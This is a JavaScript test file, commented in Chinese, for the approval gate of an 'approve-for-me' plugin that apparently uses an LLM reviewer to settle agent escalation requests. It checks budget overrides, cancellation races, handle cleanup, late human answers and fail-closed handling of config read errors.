  const { rt, state, next } = makeRt(cfg, {
    verdict: {
      decision: 'allow',
      authorizationBasis: { status: 'ok' },
      risk: 'low',
      authorization: 'high',
      reason: 'checked',
      toolCalls: 2,
      fields: { risk: 'low', auth: 'high', tools: 2, degraded: 'none' },
      budgetExceeded: ['modelCalls', 'modelOutputBytes'],
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const settle = state.settles[0];
  assert.equal(settle.outcome, 'rejected');
  assert.match(settle.reason, /model allowed, but a budget item actually exceeded; allow not honored \(exceeded: modelCalls, modelOutputBytes\)/u, 'en 档与审查器句式逐字一致（逗号分隔）');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.match(decide.degraded, /budget-exhausted:modelCalls\+budget-exhausted:modelOutputBytes/u, '降级标记不随语言');
});

test('排队段取消与到界同拍：预算计时器到点但信号已中止 → 回调按取消口径返回，不计数、不注入、不改判', async () => {
  // 取消通道静音（监听挂接不上形态，对齐装配段同拍用例）＋排队等待持续无许可：请求信号在
  // 预算到点前中止，queueBudgetTimer 到点回调复核原请求信号——已中止按取消口径返回
  // （cancelled 收敛），先到者不被到界改判。移除回调复核本用例变红：结局变 rejected、
  // 计数 1、注入在途。分支入口的二次复核（回调后、分支前的微任务间隙）是同款防线的纵深，
  // 不另设计时器注入点单独驱动。rt.review 手工接线且不向调度器透传 signal：调度器对中止的
  // 自发收束会让 review promise 先于计时器结算，隔离不到「到点同拍」窗口；生产里取消通道
  // 在场时该窗口前的取消由通道竞速收束（见「排队中请求取消」用例），排队项清理同由该用例覆盖。
  const cfg = baseConfig({
    reviewer: { timeoutMs: 40 },
    concurrency: { max: 0, queueTimeoutMs: 2000, queueCountsTowardReview: true },
  });
  const { rt, state, next } = makeRt(cfg);
  rt.onAbort = () => ({ promise: new Promise(() => {}), clear() {} });
  const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
  rt.review = async (req, _located, _pre, _cfg, opts) => {
    try {
      opts?.onQueueEnter?.();
    } catch { /* 调度入口回调故障不改变调度 */ }
    const result = await scheduler.run(
      { sessionId: 's1', callId: req?.callId },
      async (queueMs) => {
        opts?.onReviewStart?.(queueMs);
        return { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} };
      },
    );
    return result.ok === true ? result.value : { decision: 'error', reason: `审查未执行：${result.reason}`, toolCalls: 0, fields: {} };
  };
  const controller = new AbortController();
  const settledPromise = onApprovalRequest(request(controller.signal), next, rt);
  await delay(10);
  controller.abort(); // 预算到点（≈40ms）前中止；取消通道静音——到点回调是唯一可结算路径。
  const outcome = await settledPromise;
  assert.equal(outcome, 'cancelled', '到点回调不把已中止的请求改判成排队预算超时');
  assert.equal(state.settles.length, 1);
  assert.equal(state.settles[0].outcome, 'cancelled');
  assert.equal(state.settles[0].source, 'signal');
  assert.equal(state.countTimeouts, 0, '取消不计数（design §5.3）');
  assert.equal(state.injections.length, 0, '取消不注入');
});

test('装配段取消与到界同拍：计时器胜出但信号已中止 → 按取消结算、不计数、不注入（先到者不被到界改判）', async () => {
  // 取消通道静音（监听挂接不上/已摘除形态）：请求信号置中止后，装配计时器到点胜出竞速——
  // settleAssemblyTimeout 入口复核原请求信号，取消优先（design §4.3/§5.1）。移除该复核
  // （改判成装配超时）本用例变红：结局变 rejected、计数 1、注入在途。
  const cfg = baseConfig({ reviewer: { timeoutMs: 40 } });
  const { rt, state, next } = makeRt(cfg, { configForNever: true });
  rt.onAbort = () => ({ promise: new Promise(() => {}), clear() {} });
  const controller = new AbortController();
  const settledPromise = onApprovalRequest(request(controller.signal), next, rt);
  await delay(10);
  controller.abort(); // 计时器到点前中止；取消通道静音——到界是竞速唯一可结算胜者。
  const outcome = await settledPromise;
  assert.equal(outcome, 'cancelled', '到界胜者不把已中止的请求改判成超时');
  assert.equal(state.settles.length, 1);
  assert.equal(state.settles[0].outcome, 'cancelled');
  assert.equal(state.settles[0].source, 'signal');
  assert.equal(state.countTimeouts, 0, '取消不计数（design §5.3）');
  assert.equal(state.injections.length, 0, '取消不注入');
});

test('装配段账本创建时机（design §3.6）：beginAssembly 先于一切计量，装配竞速只登记账本——证据采集不在 gate 装配段', async () => {
  const cfg = baseConfig();
  const { rt, state, next } = makeRt(cfg);
  const budget = createBudget({ limits: { scannedEvents: 1 }, now: () => Date.now() });
  const seen = [];
  rt.beginAssembly = (req, c, guard, requestId) => {
    seen.push('beginAssembly');
    assert.equal(typeof requestId, 'string', '装配登记携带请求 id');
    return { budget, stopAbort: new AbortController(), finish: () => { seen.push('finish'); } };
  };
  // gate 装配竞速只做 configFor＋beginAssembly——rt.evidence 不在装配段调用
  //（证据采集在任务体 onReviewStart 之后经封存闭包执行，同账本透传；时序由 index 侧测试钉死）。
  rt.evidence = async () => { seen.push('evidence'); return { degraded: [] }; };
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  assert.equal(seen[0], 'beginAssembly', '装配段第一步创建账本（先于一切计量工作）');
  assert.equal(seen.includes('evidence'), false, 'gate 装配竞速不再调用 rt.evidence（证据采集移至任务体）');
  // 装配句柄收尾分工（design §5.1.1 双点收尾）：rt.review 已调用的形态下，gate finally 不再对装配句柄
  // 强制 finish——占位保留到任务体 workExited 与请求终态点汇合（真接线行为由 index/coordinator
  // 侧测试钉死），此处只验证 gate 不再抢先强制收尾。
  assert.equal(seen.filter((step) => step === 'finish').length, 0, 'rt.review 已调用：gate finally 不强制 finish（双点汇合收尾）');
});

test('装配句柄收尾分工：未进入审查（装配超时）时 finish 是唯一收尾入口', async () => {
  // 装配竞速未到 rt.review（configFor 迟于审查时限 resolve）→ 没有任务体会调 workExited，
  // gate finally 的 finish 承接租约收尾（恰一次；幂等由 lease 守卫承担）。超时结算后迟到
  // resolve 的装配体仍会创建句柄（beginAssembly 迟到在场）——finally 已过，迟到句柄由
  // beginAssembly 处就地自 finish：全程 finish 恰一次，租约不泄漏。
  const cfg = baseConfig({ reviewer: { timeoutMs: 40 } });
  const { rt, state, next } = makeRt(cfg, { configForDelayMs: 120 });
  const seen = [];
  rt.beginAssembly = (req, c, guard, requestId) => {
    seen.push('beginAssembly');
    return {
      budget: createBudget({ limits: { scannedEvents: 1 }, now: () => Date.now() }),
      stopAbort: new AbortController(),
      finish: () => { seen.push('finish'); },
    };
  };
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '装配超时按拒绝结算');
  assert.equal(state.settles[0].stage, 'assembly', '环节记装配');
  // 迟到装配体（configFor 120ms > 时限 40ms）在结算后仍创建句柄——等它跑完再断言收尾。
  await delay(180);
  assert.equal(seen.includes('beginAssembly'), true, '迟到装配体创建句柄');
  assert.equal(seen.filter((step) => step === 'finish').length, 1, 'rt.review 未调用：finish 恰一次释放租约（迟到句柄就地收尾）');
});

test('装配句柄收尾分工：review 同步前置段抛错（收尾登记未注册）时 finally 承接 finish', async () => {
  // review 已被调用但同步前置段抛错（onRequestSettle 注册未到达）：任务体未建立、没有
  // workExited 会来——gate finally 必须对该形态 finish 承接（租约不悬挂）；review 的
  // rejection 按内部错误结算。与「登记已到达＝双点汇合收尾、finally 不强制 finish」
  //（前两条用例）共同钉住判据边界。
  const { rt, state, next } = makeRt(baseConfig(), {
    reviewThrows: true,
    onRequestSettle: 'never',
  });
  const seen = [];
  rt.beginAssembly = () => ({
    budget: createBudget({ limits: { scannedEvents: 1 }, now: () => Date.now() }),
    stopAbort: new AbortController(),
    finish: () => { seen.push('finish'); },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', 'review 前置段抛错按拒绝结算');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide?.phase, 'decide', 'review 抛错照常落 decide 审计行');
  assert.equal(seen.filter((step) => step === 'finish').length, 1, '登记未到达：finally 承接 finish 恰一次，租约不悬挂');
});

// ── design §12.5 人工通道改型：请求信号零写入与收尾释放 ──────────────────────

test('design §12.5 请求信号零写入：全程不改写 request.signal（投影机制整体退役）', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  const controller = new AbortController();
  const req = request(controller.signal);
  const outcome = await onApprovalRequest(req, next, rt);
  assert.equal(outcome, 'allowed-once');
  assert.equal(req.signal, controller.signal, '人工应答走插件通道：请求对象离场不携带投影副作用');
  assert.equal(state.pending.filter((row) => row.op === 'clear').length, 1, '卡片状态照常清理');
});

test('§12.5 释放自身失败：不中断其余清理与结算（迟到应答自然落 no-pending）', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  rt.humanRelease = () => {
    throw new Error('release boom');
  };
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once', '释放失败不影响结算结果');
  // 释放失败只影响迟到应答的拒绝路径：不写错误审计行、不打断 pending 清理。
  assert.equal(state.audits.some((entry) => entry.phase === 'error' && entry.source === 'signal'), false, '释放失败不是信号故障');
  assert.equal(state.pending.filter((entry) => entry.op === 'clear').length, 1, '卡片状态清理照常执行');
});

test('§12.5 迟到应答不改判：结算释放后兑现等待 Promise 不产生第二条 decide 行', async () => {
  const { rt, state, next } = makeRt(baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 5000 } }), { reviewDelayMs: 60 });
  const promise = onApprovalRequest(request(), next, rt);
  await tick();
  state.humanWaiters[0].resolve('allowed-once');
  assert.equal(await promise, 'allowed-once');
  await new Promise((resolvePromise) => setTimeout(resolvePromise, 30));
  assert.equal(state.audits.filter((row) => row.phase === 'decide').length, 1, '结算后迟到到达不追加 decide 行');
  assert.equal(state.humanReleases.length, 1, '收尾释放照常');
});

// ── requirements §4.1 逃逸出口的生效配置读取防抛 ────────────────────────────

test('requirements §4.1 gate catch 自含：生效配置读取抛错不外抛，语言回落 en，注入走通道故障模板', async () => {
  const { rt, state, next } = makeRt(baseConfig()); // language zh：读取抛错时应回落 en
  rt.configFor = () => {
    throw new Error('cfg boom');
  };
  rt.cfg = () => {
    throw new Error('cfg read boom');
  };
  // 现行行为：读取按未取得配置处理，语言回落 en、注入上限回落 2048，fail-closed 照常。
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.injections.length, 1, '逃逸仍注入（通道故障模板）');
  assert.equal(
    state.injections[0].split('\n')[0],
    '[approve-for-me] Automatic approval channel failure; this escalation request is treated as rejected.',
    '配置不可读时语言回落 en（zh 配置不生效）',
  );
  assert.match(state.injections[0], /Reason: reviewer internal error: Error: cfg boom/u);
  const errorRow = state.audits.find((row) => row.phase === 'error');
  assert.ok(errorRow, '「审查器内部错误」审计行必须照写');
});

test('§4.1 preset 读取抛错不外抛：两处读取（审查 opts 与结算记录）各自防抛，审查照常执行', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  rt.preset = () => {
    throw new Error('preset boom');
  };
  // preset 在审查调用 opts（gate.js 主流程）与结算记录两处被读取，两处都必须防抛：
  // 只防结算一处时审查仍被中止（rejected/error 且零审查发起），本用例以审查发起数区分两条路径。
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(state.reviewSignals.length, 1, 'preset 读取失败不得中止审查（审查照常发起）');
  assert.equal(outcome, 'allowed-once', '结论按默认判定放行（未被翻成内部异常拒绝）');
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'allowed-once', source: 'llm' });
  assert.equal(settle.preset, undefined, '结算记录的 preset 读取防抛：字段缺失');
});
